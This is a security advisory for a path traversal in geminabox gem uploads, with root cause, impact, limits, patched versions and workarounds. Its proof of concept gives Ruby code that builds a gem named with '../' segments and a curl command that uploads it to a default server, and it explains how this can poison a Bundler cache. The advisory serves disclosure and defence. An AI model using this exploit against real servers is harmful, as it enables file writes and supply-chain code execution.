---
title: Unsanitised gem name on upload allows file writes outside the gems directory
summary: Anyone who can upload a gem (by default, anyone) can put ../ in its name and write .gem files outside the gems folder, enough to poison a Bundler cache on the same disk.
ghsa: GHSA-rxr4-84rf-f47h
repo: geminabox/geminabox
severity: medium
cwes: [CWE-22]
ecosystem: rubygems
packages:
  - { name: geminabox, affected: '= 4.0.0', patched: 4.0.1 }
  - { name: geminabox, affected: '< 3.1.1', patched: 3.1.1 }
fixes:
  - https://github.com/geminabox/geminabox/commit/536596b59fe8712ac15359e524e747061054eda0
  - https://github.com/geminabox/geminabox/commit/6e376b38fd633f112e1fb20eadb38b0e88f981bc
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: andynu, role: remediation_developer }
timeline:
  - { date: 2026-09-27, event: reported }
  - { date: 2026-09-27, event: triaged }
  - { date: 2026-09-27, event: patched }
  - { date: 2026-09-27, event: released, note: 4.0.1 and 3.1.1 }
  - { date: 2026-09-27, event: published }
links:
  - { label: 4.0.1 release notes, url: 'https://github.com/geminabox/geminabox/releases/tag/v4.0.1' }
  - { label: 3.1.1 release notes, url: 'https://github.com/geminabox/geminabox/releases/tag/v3.1.1' }
  - { label: 'Download and delete path containment (#770)', url: 'https://github.com/geminabox/geminabox/pull/770' }
---

## Summary

geminabox builds the storage path for an uploaded gem from the name inside the gem's own spec, without validating it. A gem whose name contains `../` is written outside the gems directory. With the default configuration no authentication is needed: the shipped `config.ru` runs the server without authentication, and uploads are enabled by default.

Fixed in **4.0.1** and **3.1.1**.

## Details

`IncomingGem#get_name` builds the filename from `spec.name`, and `dest_filename` joins it onto `File.join(Geminabox.data, "gems", name)`. `GemStore#atomic_write` then moves the upload there with `File.rename`. `spec.name` comes from inside the uploaded `.gem`, and RubyGems does not validate a spec when it reads one. The only check, `IncomingGem#valid?`, confirmed that `spec`, `spec.name` and `spec.version` were present and never called `spec.validate`.

Both upload endpoints are affected: `POST /api/v1/gems` (used by `gem push`) and `POST /upload` (used by the web form and `gem inabox`).

## Proof of concept

Build a gem whose name escapes the gems directory. An attacker can write the archive by hand, and passing `skip_validation` here does the same:

```ruby
require "rubygems/package"
spec = Gem::Specification.new do |s|
  s.name = "../../../../tmp/pwned"
  s.version = "1.0.0"
  s.summary = "x"
  s.authors = ["x"]
end
Gem::Package.build(spec, true, false, "evil.gem")
```

Upload it to a default geminabox:

```sh
curl -H "Content-Type: application/octet-stream" --data-binary @evil.gem http://host:9292/api/v1/gems
```

geminabox 4.0.0 responds `200 Gem ../../../../tmp/pwned-1.0.0.gem received and indexed.` and writes `/tmp/pwned-1.0.0.gem`, outside `Geminabox.data/gems`. `Gem::Package.new("evil.gem").spec.name` returns the `../` name unchanged.

## Impact

Anyone who can upload can create any file named `*-<version>.gem` that the server process has permission to write, in any existing directory on the same filesystem as the data directory. Adding `overwrite=true` to the request also replaces existing files, whatever `allow_replace` is set to. The written file is always a valid gem, not arbitrary bytes. That is still enough to poison a Bundler or vendor gem cache on the same filesystem, so that a later `bundle install` runs the attacker's code. Elsewhere the effect is creating, overwriting or clobbering `.gem` files. The replacement check also reads the outside path (`Digest::SHA1.file(gem.dest_filename)`) before writing.

Limits: the final path component always ends in `-<version>.gem`, the target directory must already exist (`File.rename` does not create one), and it must be on the same filesystem as `Geminabox.data`, or the rename fails with `EXDEV`.

## Patches

4.0.1 and 3.1.1 reject any upload whose gem name does not match RubyGems' own name rule (`Gem::Specification::VALID_NAME_PATTERN`) or whose resulting filename is not a bare filename. Such uploads get `400 Cannot process gem` before any filesystem path is touched.

Both also add a containment check to gem downloads and `DELETE /gems/*.gem` (#770). Those handlers also built paths from the request, but `Rack::Protection::PathTraversal`, which Sinatra enables by default, already blocked traversal there, so default deployments were not exposed through them.

**3.1.1** carries the same fixes for the 3.x line, plus the same containment check for the RubyGems proxy's file handling, which 4.0 removed. Users on older versions should upgrade to 3.1.1 or 4.0.1.

## Workarounds

- If the server does not need to accept uploads, set `Geminabox.allow_upload = false`.
- Otherwise, require authentication for `POST /upload` and `POST /api/v1/gems` so that only trusted clients can upload, for example with `Rack::Auth::Basic` in `config.ru` or in a reverse proxy.
- Running geminabox as a user that can only write inside its data directory limits which paths an upload can reach.

## Credit

Thanks to @NotAFlightRisk for finding and reporting this privately, and for a clear report with a working proof of concept and a careful account of its limits.
